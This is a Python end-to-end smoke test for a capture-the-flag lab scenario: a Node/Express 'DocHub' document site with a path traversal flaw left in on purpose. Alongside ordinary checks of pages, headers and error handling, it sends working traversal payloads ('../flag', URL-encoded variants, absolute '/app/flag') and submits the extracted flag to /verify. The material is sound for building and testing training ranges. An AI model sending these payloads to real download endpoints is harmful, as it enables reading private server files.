#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 #9（path-traversal-node-express）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查（不泄露 flag）
  2. DocHub 首页、资料列表、浅色样式、favicon、Nginx 安全响应头
  3. 3 份公开资料正常下载（Content-Type / Content-Disposition / 长度 / 内容）
  4. 首页无题面、Hint、Flag 表单、/verify 入口
  5. 缺失/空/非字符串 file 参数 400；不存在文件 404 且不泄露内部路径
  6. 直接访问 flag 的 URL 与静态路径不可得；公开资料不被静态直出
  7. 真实路径遍历：../flag、URL 编码（..%2F、%2e%2e%2f）、绝对路径 /app/flag
  8. 双重编码负向对照（单次解码，返回 404）
  9. /verify 正例、错误、缺失、空值、非字符串、畸形 JSON、非 JSON 请求
 10. 漏洞利用与非法请求之后，首页、公开下载、健康检查仍然可用

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:3000 \
      --expected-flag "flag{dev_path_traversal_node_express_2026}"
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from typing import Any

FLAG_RE = re.compile(r"flag\{[^}\r\n]{1,200}\}")


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def request(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 15.0,
) -> tuple[int, dict[str, str], bytes, str]:
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            return resp.status, resp_headers, resp.read(), resp.geturl()
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read() if err.fp else b""
        return err.code, resp_headers, body, err.geturl()


def get(
    opener: urllib.request.OpenerDirector,
    url: str,
    timeout: float = 15.0,
) -> tuple[int, dict[str, str], bytes, str]:
    # identity：避免 gzip 影响 Content-Length 与下载内容的精确断言
    return request(
        opener,
        "GET",
        url,
        headers={"Accept-Encoding": "identity", "User-Agent": "cns-dochub-smoke/1.0"},
        timeout=timeout,
    )


def json_post(
    opener: urllib.request.OpenerDirector,
    url: str,
    payload: dict[str, Any],
    timeout: float = 15.0,
) -> tuple[int, dict[str, str], bytes, str]:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    return request(
        opener,
        "POST",
        url,
        data=data,
        headers={
            "Content-Type": "application/json; charset=utf-8",
            "Accept-Encoding": "identity",
        },
        timeout=timeout,
    )


def decode(raw: bytes) -> str:
    return raw.decode("utf-8", errors="replace")


def as_json(raw: bytes) -> dict[str, Any]:
    try:
        parsed = json.loads(raw.decode("utf-8", errors="replace"))
    except (ValueError, TypeError):
        return {}
    return parsed if isinstance(parsed, dict) else {}


def contains_flag(text: str, expected: str) -> bool:
    """判断响应是否包含当前实例的 flag 或任意 flag{...} 形态的值。"""
    if expected and expected in text:
        return True
    return FLAG_RE.search(text) is not None


def extract_flag(raw: bytes, expected: str) -> str:
    text = decode(raw).strip()
    if expected and text == expected:
        return expected
    match = FLAG_RE.search(text)
    if match:
        return match.group(0)
    return text if expected and text == expected else ""


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="path-traversal-node-express end-to-end smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:3000", help="靶场实例访问地址")
    parser.add_argument(
        "--expected-flag",
        default="",
        help="期望的 flag（调度器注入值）；不填则用路径遍历获得的 flag 做 /verify 校验",
    )
    parser.add_argument("--timeout", type=float, default=15.0, help="单次 HTTP 请求超时秒数")
    args = parser.parse_args()

    base = args.base_url.rstrip("/")
    expected = args.expected_flag.strip()
    timeout = args.timeout
    c = Checker()
    opener = urllib.request.build_opener()

    print(f"=== path-traversal-node-express smoke test | base={base} ===")
    if expected:
        print(f"[INFO] expected flag supplied: {expected}")
    else:
        print("[INFO] no --expected-flag supplied; the flag obtained via traversal will be validated by /verify")

    # ------------------------------------------------------------------ 1. 健康检查
    status, health_headers, raw, _ = get(opener, f"{base}/healthz", timeout)
    health = as_json(raw)
    c.check(
        "healthz returns 200 with status UP",
        status == 200
        and health.get("status") == "UP"
        and health.get("app") == "UP"
        and health.get("service") == "dochub",
        f"HTTP {status} {decode(raw).strip()}",
    )
    c.check(
        "healthz response does not leak the flag",
        not contains_flag(decode(raw), expected),
        "no flag pattern in health JSON",
    )

    # ------------------------------------------------------------------ 2. 首页与静态资源
    status, home_headers, raw, _ = get(opener, f"{base}/", timeout)
    home = decode(raw)
    c.check(
        "home page renders the DocHub document center",
        status == 200
        and "<title>DocHub 文档中心</title>" in home
        and "资料列表" in home
        and "DocHub" in home,
        f"HTTP {status} bytes={len(raw)}",
    )

    public_names = ["product-manual.md", "training-guide.txt", "quarterly-report.txt"]
    public_titles = ["DocHub 产品手册 v2.4", "新成员培训资料", "2026 年第四季度产品报告"]
    card_count = home.count('class="download-btn"')
    c.check(
        "home page lists all three public documents with download links",
        all(name in home for name in public_names)
        and all(title in home for title in public_titles)
        and all(f'href="/download?file={name}"' in home for name in public_names)
        and card_count == 3,
        f"cards={card_count} names={','.join(public_names)}",
    )

    forbidden_tokens = (
        "路径遍历",
        "漏洞",
        "题目",
        "提示",
        "Flag",
        "flag",
        "提交",
        "CWE",
        "OWASP",
        "难度",
        "Hint",
        "hint",
        "/verify",
        "healthz",
        "<form",
    )
    found_tokens = [token for token in forbidden_tokens if token in home]
    c.check(
        "home page contains no challenge hints, flag form or verify entry",
        not found_tokens,
        "only DocHub branding, navigation-free hero and document cards are rendered"
        if not found_tokens
        else f"unexpected tokens: {found_tokens}",
    )
    c.check(
        "home page does not contain the flag",
        not contains_flag(home, expected),
        "no flag pattern in HTML",
    )

    status, css_headers, raw, _ = get(opener, f"{base}/static/style.css", timeout)
    css = decode(raw)
    c.check(
        "stylesheet loads with CSS content type and light theme rules",
        status == 200
        and css_headers.get("content-type", "").startswith("text/css")
        and len(raw) > 2000
        and ".doc-card" in css
        and ".download-btn" in css
        and "#f4f7fb" in css,
        f"HTTP {status} content-type={css_headers.get('content-type')} bytes={len(raw)}",
    )

    status, favicon_headers, raw, _ = get(opener, f"{base}/static/favicon.svg", timeout)
    c.check(
        "favicon loads as SVG",
        status == 200
        and favicon_headers.get("content-type", "").startswith("image/svg+xml")
        and b"<svg" in raw,
        f"HTTP {status} content-type={favicon_headers.get('content-type')}",
    )

    csp = home_headers.get("content-security-policy", "")
    c.check(
        "Nginx adds baseline security headers and hides X-Powered-By",
        "default-src 'self'" in csp
        and "script-src 'none'" in csp
        and home_headers.get("x-content-type-options") == "nosniff"
        and home_headers.get("x-frame-options") == "DENY"
        and home_headers.get("referrer-policy") == "no-referrer"
        and "x-powered-by" not in home_headers,
        f"csp={'present' if csp else 'missing'} nosniff={home_headers.get('x-content-type-options')} frame={home_headers.get('x-frame-options')}",
    )

    # ------------------------------------------------------------------ 3. 公开资料正常下载
    public_docs = [
        ("product-manual.md", "text/markdown; charset=utf-8", "DocHub 产品手册 v2.4"),
        ("training-guide.txt", "text/plain; charset=utf-8", "DocHub 新成员培训资料"),
        ("quarterly-report.txt", "text/plain; charset=utf-8", "DocHub 2026 年第四季度产品报告"),
    ]
    public_bodies: dict[str, bytes] = {}
    for filename, expected_type, needle in public_docs:
        url = f"{base}/download?file={urllib.parse.quote(filename)}"
        status, headers, raw, _ = get(opener, url, timeout)
        public_bodies[filename] = raw
        text = decode(raw)
        content_type = headers.get("content-type", "")
        disposition = headers.get("content-disposition", "")
        c.check(
            f"{filename} downloads with correct type, attachment header and content",
            status == 200
            and content_type == expected_type
            and disposition.startswith("attachment;")
            and f'filename="{filename}"' in disposition
            and needle in text
            and headers.get("content-length") == str(len(raw)),
            f"HTTP {status} content-type={content_type} disposition={disposition} bytes={len(raw)}",
        )

    c.check(
        "public documents do not contain the flag",
        not any(contains_flag(decode(body), expected) for body in public_bodies.values()),
        "3 public documents scanned",
    )

    # ------------------------------------------------------------------ 4. 非法输入与 404
    status, headers, raw, _ = get(opener, f"{base}/download?file=missing-report.txt", timeout)
    missing_text = decode(raw)
    no_internals = all(
        token not in missing_text for token in ("/app/docs", "node_modules", "ENOENT", "Error:", " at ")
    )
    c.check(
        "nonexistent document returns a friendly 404 page without internals",
        status == 404
        and "未找到该文档" in missing_text
        and "返回文档中心" in missing_text
        and no_internals,
        f"HTTP {status} bytes={len(raw)}",
    )

    status, _, raw, _ = get(opener, f"{base}/download", timeout)
    c.check(
        "missing file parameter returns 400",
        status == 400 and "下载参数有误" in decode(raw),
        f"HTTP {status}",
    )

    status, _, raw, _ = get(opener, f"{base}/download?file=", timeout)
    c.check(
        "empty file parameter returns 400",
        status == 400 and "下载参数有误" in decode(raw),
        f"HTTP {status}",
    )

    status, _, raw, _ = get(opener, f"{base}/download?file%5B%5D=product-manual.md", timeout)
    c.check(
        "non-string file parameter returns 400",
        status == 400 and "下载参数有误" in decode(raw),
        f"HTTP {status} (array parameter file[]=...)",
    )

    # ------------------------------------------------------------------ 5. 直接访问 flag / 公开资料的静态路径
    direct_paths = ["/flag", "/flag.txt", "/app/flag", "/static/flag", "/static/flag.txt", "/docs/flag"]
    direct_results = []
    for path in direct_paths:
        s, _, r, _ = get(opener, f"{base}{path}", timeout)
        direct_results.append((path, s, contains_flag(decode(r), expected)))
    c.check(
        "flag is not reachable via direct URL or static paths",
        all(code in (400, 403, 404) and not leaked for _, code, leaked in direct_results),
        ", ".join(f"{path}={code}" for path, code, _ in direct_results),
    )

    static_doc_paths = [
        "/docs/product-manual.md",
        "/static/docs/product-manual.md",
        "/static/product-manual.md",
    ]
    static_results = []
    for path in static_doc_paths:
        s, _, r, _ = get(opener, f"{base}{path}", timeout)
        static_results.append((path, s, contains_flag(decode(r), expected)))
    c.check(
        "public documents are not exposed as static files",
        all(code in (403, 404) and not leaked for _, code, leaked in static_results),
        ", ".join(f"{path}={code}" for path, code, _ in static_results),
    )

    # ------------------------------------------------------------------ 6. 真实路径遍历读取 /app/flag
    status, traversal_headers, traversal_raw, _ = get(opener, f"{base}/download?file=../flag", timeout)
    extracted = extract_flag(traversal_raw, expected)
    c.check(
        "../flag traversal returns the runtime flag",
        status == 200
        and bool(extracted)
        and (not expected or extracted == expected)
        and decode(traversal_raw).strip() == extracted,
        f"HTTP {status} flag={extracted or decode(traversal_raw)[:80]}",
    )

    encoded_cases = [
        ("..%2Fflag", "/download?file=..%2Fflag"),
        ("%2e%2e%2fflag", "/download?file=%2e%2e%2fflag"),
    ]
    for label, path in encoded_cases:
        status, _, raw, _ = get(opener, f"{base}{path}", timeout)
        value = extract_flag(raw, expected)
        c.check(
            f"URL-encoded traversal {label} returns the same flag",
            status == 200 and bool(extracted) and value == extracted,
            f"HTTP {status} flag={value or decode(raw)[:80]}",
        )

    status, _, raw, _ = get(opener, f"{base}/download?file=/app/flag", timeout)
    absolute_value = extract_flag(raw, expected)
    c.check(
        "absolute path /app/flag is also readable (path.resolve behavior)",
        status == 200 and bool(extracted) and absolute_value == extracted,
        f"HTTP {status} flag={absolute_value or decode(raw)[:80]}",
    )

    flag_disposition = traversal_headers.get("content-disposition", "")
    c.check(
        "traversed flag is returned as an attachment named flag",
        flag_disposition == 'attachment; filename="flag"'
        and traversal_headers.get("content-type", "").startswith("application/octet-stream")
        and traversal_headers.get("content-length") == str(len(traversal_raw)),
        f"content-type={traversal_headers.get('content-type')} disposition={flag_disposition} bytes={len(traversal_raw)}",
    )

    status, _, raw, _ = get(opener, f"{base}/download?file=%252e%252e%252fflag", timeout)
    c.check(
        "double-encoded traversal is not decoded twice (negative control)",
        status == 404 and not contains_flag(decode(raw), expected),
        f"HTTP {status} (single URL decoding only)",
    )

    c.check(
        "extracted flag matches the expected value",
        (extracted == expected) if expected else bool(FLAG_RE.fullmatch(extracted)),
        f"expected={expected or '(not supplied)'} extracted={extracted}",
    )

    # ------------------------------------------------------------------ 7. /verify 行为
    verify_bodies: list[str] = []

    status, _, raw, _ = json_post(opener, f"{base}/verify", {"flag": extracted}, timeout)
    verify_bodies.append(decode(raw))
    c.check(
        "/verify accepts the flag extracted through traversal",
        status == 200 and as_json(raw).get("passed") is True,
        f"HTTP {status} {decode(raw).strip()}",
    )

    status, _, raw, _ = json_post(opener, f"{base}/verify", {"flag": "flag{definitely_wrong_value}"}, timeout)
    verify_bodies.append(decode(raw))
    c.check(
        "/verify rejects a wrong flag",
        status == 200 and as_json(raw).get("passed") is False,
        f"HTTP {status} {decode(raw).strip()}",
    )

    status, _, raw, _ = json_post(opener, f"{base}/verify", {"not_flag": "x"}, timeout)
    verify_bodies.append(decode(raw))
    c.check(
        "/verify rejects a missing flag field",
        status == 200 and as_json(raw).get("passed") is False,
        f"HTTP {status} {decode(raw).strip()}",
    )

    status, _, raw, _ = json_post(opener, f"{base}/verify", {"flag": ""}, timeout)
    verify_bodies.append(decode(raw))
    c.check(
        "/verify rejects an empty flag",
        status == 200 and as_json(raw).get("passed") is False,
        f"HTTP {status} {decode(raw).strip()}",
    )

    non_string_results = []
    for value in (12345, ["flag"], {"value": "flag"}):
        s, _, r, _ = json_post(opener, f"{base}/verify", {"flag": value}, timeout)
        verify_bodies.append(decode(r))
        non_string_results.append((s, as_json(r).get("passed")))
    c.check(
        "/verify rejects non-string flag values",
        all(s == 200 and passed is False for s, passed in non_string_results),
        f"number/array/object -> {non_string_results}",
    )

    status, _, raw, _ = request(
        opener,
        "POST",
        f"{base}/verify",
        data=b'{"flag": "unterminated',
        headers={"Content-Type": "application/json", "Accept-Encoding": "identity"},
        timeout=timeout,
    )
    verify_bodies.append(decode(raw))
    c.check(
        "/verify treats malformed JSON as not passed",
        status == 200 and as_json(raw).get("passed") is False,
        f"HTTP {status} {decode(raw).strip()}",
    )

    status, _, raw, _ = request(
        opener,
        "POST",
        f"{base}/verify",
        data=json.dumps({"flag": extracted}).encode("utf-8"),
        headers={"Content-Type": "text/plain", "Accept-Encoding": "identity"},
        timeout=timeout,
    )
    verify_bodies.append(decode(raw))
    c.check(
        "/verify ignores a non-JSON body and does not pass",
        status == 200 and as_json(raw).get("passed") is False,
        f"HTTP {status} {decode(raw).strip()}",
    )

    c.check(
        "/verify responses never echo the flag",
        not any(contains_flag(body, expected) for body in verify_bodies),
        f"{len(verify_bodies)} verification responses scanned; only passed booleans returned",
    )

    # ------------------------------------------------------------------ 8. 利用后业务与健康状态回归
    status, _, raw, _ = get(opener, f"{base}/", timeout)
    c.check(
        "home page still renders after exploit and failed requests",
        status == 200 and "资料列表" in decode(raw) and "<title>DocHub 文档中心</title>" in decode(raw),
        f"HTTP {status}",
    )

    status, _, raw, _ = get(opener, f"{base}/download?file=product-manual.md", timeout)
    c.check(
        "public downloads still work after traversal",
        status == 200 and raw == public_bodies["product-manual.md"],
        f"HTTP {status} bytes={len(raw)}",
    )

    status, _, raw, _ = get(opener, f"{base}/healthz", timeout)
    c.check(
        "service remains healthy after malformed and traversal requests",
        status == 200 and as_json(raw).get("status") == "UP",
        f"HTTP {status} {decode(raw).strip()}",
    )

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
